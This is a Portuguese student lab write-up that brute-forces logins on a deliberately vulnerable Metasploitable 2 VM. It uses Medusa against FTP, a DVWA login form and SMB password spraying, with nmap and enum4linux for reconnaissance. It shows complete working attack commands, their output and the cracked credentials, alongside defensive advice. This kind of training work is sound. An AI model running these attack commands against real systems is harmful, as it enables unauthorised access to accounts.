# Desafio DIO: Criando um Ataque de Brute Force de senhas com Medusa e Kali Linux

# Introdução

Os desafios de projeto são bem práticos, então vou anotar o que eu fizer na prática. 
Essa é uma simulação de ataque de força bruta de senhas usando o software Medusa e o Kali Linux.

**É importante ressaltar que todos os testes foram feitos em um ambiente controlado, em máquinas vulneráveis minhas.**

---
# Laboratório

## Medusa

É uma ferramenta voltada para ataques de brute force em rede. Ela funciona em diversos protocolos, usando wordslists para realizar os ataques.

## Preparando o Ambiente

Vamos trabalhar com duas máquinas virtuais, vou utilizar o Virtual Box da Oracle. Baixar a imagem do kali linux para ser a máquina atacante e o Metasploitable 2 para ser o alvo para ser atacado.

É preciso configurar a rede das VMs, elas precisam estar em host-only, pois é necessário que as duas estejam na mesma rede consigam se encontrar pelo endereço IP.

No metasploitable 2, é preciso criar uma snapshot, pois como vamos comprometer a máquina, é necessário conseguir restaurar o estado original da máquina rapidamente. No virtual box, vamos em máquina e criar snapshot.

Para entrar no metasploitable, o user e a senha é msfadmin. Após isso, com as duas VMs rodando, vamos verificar e anotar o endereço ip das duas máquinas virtuais.

## Alcançando a Máquina Vulnerável

Após configurar o ambiente, é necessário verificar se o kali linux consegue alcançar o metasploitable pela rede. Para isso:
```bash
ping -c 3 192.168.56.101
```

Resposta:
```bash
PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=1.26 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=1.43 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=1.57 ms

--- 192.168.56.101 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2003ms
rtt min/avg/max/mdev = 1.257/1.418/1.569/0.127 ms

```

Vamos simular um cenário de um servidor FTP antigo que pode estar com falhas de segurança. Vamos enumerar os serviços que estão rodando com o nmap.
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
Estamos scaneando algumas portas de serviços muito utilizados.

Resposta:
```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 09:43 -0300
Nmap scan report for 192.168.56.101
Host is up (0.00086s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:73:ED:57 (Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.32 seconds
```
Da para ver que várias portas abertas. Além disso, dá para ver a versão de cada serviço.

Para confirmar que o ftp realmente está ativo:
```bash
ftp 192.168.56.101
```

Resposta:
```bash
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:tuscoco):
```
Da para ver que o serviço está ativo, mas ainda não sabemos o name, por isso vamos usar força bruta.

## Primeiro Ataque de Força Bruta

Para fazer o ataque de força bruta, vou usar arquivos de texto contendo usuários e nomes comuns para tentar invadir o sistema.

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
Com esses comandos, criei dois arquivos bem simples para fazer um teste do ataque.

Para realizar o ataque de força bruta, usei o comando:
```bash
medusa -h 192.168.56.101 -U users.txt -P password.txt -M ftp -t 6
```

Resposta:
```bash
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-18 09:57:36 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: password (1 of 4 complete)
2026-12-18 09:57:36 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: 123456 (2 of 4 complete)
2026-12-18 09:57:36 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: msfadmin (1 of 4 complete)
2026-12-18 09:57:36 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: msfadmin (3 of 4 complete)
2026-12-18 09:57:36 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-18 09:57:37 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 3 complete) Password: password (2 of 4 complete)
2026-12-18 09:57:37 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 3 complete) Password: 123456 (3 of 4 complete)
2026-12-18 09:57:37 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 3 complete) Password: qwerty (4 of 4 complete)
2026-12-18 09:57:39 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 4 complete) Password: qwerty (4 of 4 complete)
2026-12-18 09:57:39 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: 123456 (1 of 4 complete)
2026-12-18 09:57:39 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: password (2 of 4 complete)
2026-12-18 09:57:40 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: qwerty (3 of 4 complete)
2026-12-18 09:57:40 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: 123456 (1 of 4 complete)
2026-12-18 09:57:40 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 5 complete) Password: msfadmin (4 of 4 complete)
2026-12-18 09:57:42 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: password (2 of 4 complete)
2026-12-18 09:57:42 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: qwerty (3 of 4 complete)
2026-12-18 09:57:42 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: msfadmin (4 of 4 complete)
```
O medusa mostra com "[Success]" a combinação que der certo.

Para se proteger, é necessário tomar algumas medidas:
- Desativar serviços desnecessários e não deixá-los abertos
- Usar uma combinação de senha complexa
- Não usar usuário e senha igual
- Bloqueio por número de tentativas
- Usar MFA
- Sempre manter serviços atualizados

## Ataque de Força Bruta em Formulários de Login Web

Nesse teste, testei um tipo de ataque muito utilizado, onde um atacante simula várias e várias tentativas de preenchimento de um formulário de login para tentar descobrir as credenciais.

Utilizei o DVWA, um serviço web propositalmente vulnerável rodando no Metasploitable. No navegador, entrei no endereço: 192.168.56.101/dvwa/login.php.

Antes de realizar o ataque, criei wordlists para utilizar no medusa. Como as wordlists que criei anteriormente são bem básicas, peguei uma wordlist pública no github e colei nos arquivos apenas algumas amostras, e coloquei as credenciais corretas no meio, para fazer um teste um pouco mais robusto.
Link da lista: https://github.com/danielmiessler/seclists

Depois, realizei um teste utilizando o medusa.
```bash
medusa -h 192.168.56.101 -U users.txt -P password.txt -M web-form -t 6 \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<valor>; security=high"
```

Uma parte da resposta:
```bash
2026-12-18 10:59:55 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: ulysses (1 of 24 complete)
2026-12-18 10:59:58 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: insearchoflosttime (2 of 24 complete)
2026-12-18 11:00:01 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: in_search_of_lost_time (3 of 24 complete)
2026-12-18 11:00:04 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: don quixote (4 of 24 complete)
2026-12-18 11:00:07 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: donquixote (5 of 24 complete)
2026-12-18 11:00:10 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: in search of lost time (6 of 24 complete)
2026-12-18 11:00:13 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: don_quixote (7 of 24 complete)
2026-12-18 11:00:16 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: password (8 of 24 complete)
2026-12-18 11:00:19 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: one hundred years of solitude (9 of 24 complete)
ERROR: [web-form.mod] No data received
2026-12-18 11:00:21 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: msfadmin (10 of 24 complete)
2026-12-18 11:00:25 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: onehundredyearsofsolitude (11 of 24 complete)
2026-12-18 11:00:28 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: thegreatgatsby (12 of 24 complete)
ERROR: [web-form.mod] No data received
2026-12-18 11:00:30 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: one_hundred_years_of_solitude (13 of 24 complete)
2026-12-18 11:00:31 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: the_great_gatsby (14 of 24 complete)
ERROR: [web-form.mod] No data received
2026-12-18 11:00:33 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: the great gatsby (15 of 24 complete)
2026-12-18 11:00:40 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: moby dick (16 of 24 complete)
2026-12-18 11:00:43 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: mobydick (17 of 24 complete)
2026-12-18 11:00:46 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: moby_dick (18 of 24 complete)
2026-12-18 11:00:49 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: war and peace (19 of 24 complete)
2026-12-18 11:00:52 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: warandpeace (20 of 24 complete)
2026-12-18 11:00:55 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: war_and_peace (21 of 24 complete)
2026-12-18 11:00:58 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 0 complete) Password: the bible (22 of 24 complete)
2026-12-18 11:01:01 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 1 complete) Password: thebible (23 of 24 complete)
2026-12-18 11:01:04 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: aaliyah (1 of 19, 1 complete) Password: the_bible (24 of 24 complete)
```

## Ataque em Cadeia

Esse ataque é a simulação de um caso em que eu consegui acesso a uma rede interna por algum meio, utilizando um SMB ativo para realizar um ataque. Esse ataque cobre uma limitação do brute force, pois a maioria dos sistemas modernos bloqueiam muitas tentativas de login de um mesmo usuário, limitação que pode ser resolvida, usando password spraying.

O Password Spraying testa senhas em diferentes usuários válidos, driblando o bloqueio que seria feito na força bruta.

Nesse ataque, eu testei e simulei um ambiente corporativo mal configurado, que é uma porta aberta para atacantes. Nesse caso, atacantes usam usuários previsíveis e senhas fracas para acessar o sistema.

Antes do ataque, fiz uma enumeração de usuários, para não gastar tentativas de ataque em usuários que nem existem no sistema. Utilizei o enum4linux.
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

Na saída, há isso:
```bash
user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]
user:[bin] rid:[0x3ec]
user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]
user:[proftpd] rid:[0x4ca]
user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b8]
user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]
user:[mysql] rid:[0x4c2]
user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]
user:[backup] rid:[0x42c]
user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]
user:[sys] rid:[0x3ee]
user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]
user:[service] rid:[0xbbc]
user:[list] rid:[0x434]
user:[irc] rid:[0x436]
user:[ftp] rid:[0x4be]
```
Essa é a base do ataque.

Depois que consegui usernames de vários usuários, criei uma nova wordlist para fazer o ataque.
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Agora, realizei o ataque com o comando:
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

Resposta:
```bash
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: password (1 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: 123456 (2 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: Welcome123 (3 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: msfadmin (4 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: password (1 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: 123456 (2 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: Welcome123 (3 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: msfadmin (4 of 4 complete)
2026-12-18 11:33:13 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: password (1 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: 123456 (2 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: Welcome123 (3 of 4 complete)
2026-12-18 11:33:13 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 4 complete) Password: msfadmin (4 of 4 complete)
```

Após isso, verifiquei se as credenciais encontradas e ditas como corretas dão certo mesmo:
```bash
smbclient -L //192.168.56.101 -U msfadmin
```

Resposta:
```bash
Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE

```
Isso confirma que o ataque deu certo.

Para se proteger desse tipo de ataque:
- MFA
- Senhas fortes
- Rate Limit por IP
- Monitoramento de Logs
- Segmentação da rede
- Auditorias regulares

---